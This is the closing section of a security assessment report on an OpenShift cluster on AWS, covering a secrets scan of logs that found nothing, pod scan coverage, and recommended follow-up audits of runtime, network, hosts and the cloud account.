*   **Log Scan Coverage:**
    No sensitive patterns were detected in the logs. The following patterns were checked: AWS Access Key, Google API Key, Private Key Header, Generic Password/Token.

*   **Pod Security Scan:**
    The structured findings listed in the "Detailed Findings" section of this report were derived from the output of the offline pod security scan. All issues identified by the scan have been incorporated into this analysis.

*   **Further Research:**
    *   **Runtime Security:** Deploy a runtime security tool (e.g., Falco, Sysdig Secure) to monitor for anomalous behavior within running containers, such as unexpected process executions or outbound network connections.
    *   **Live Network Analysis:** Perform a live network traffic analysis to confirm lateral movement paths and identify any unencrypted internal communication that could be intercepted.
    *   **Underlying Host Security:** Conduct a configuration audit of the worker node instances (EC2) and the underlying OS (RHEL CoreOS), including CIS benchmarks for the OS and Docker/CRI-O runtime.
    *   **Cloud Misconfigurations:** Perform a full security audit of the associated AWS account, checking for IAM misconfigurations, overly permissive security groups, and public S3 buckets.

---

*This analysis is based on the provided YAML files and offline summaries. It may not represent the full security posture of the live OpenShift cluster. It is recommended to perform a comprehensive security audit on the live environment.*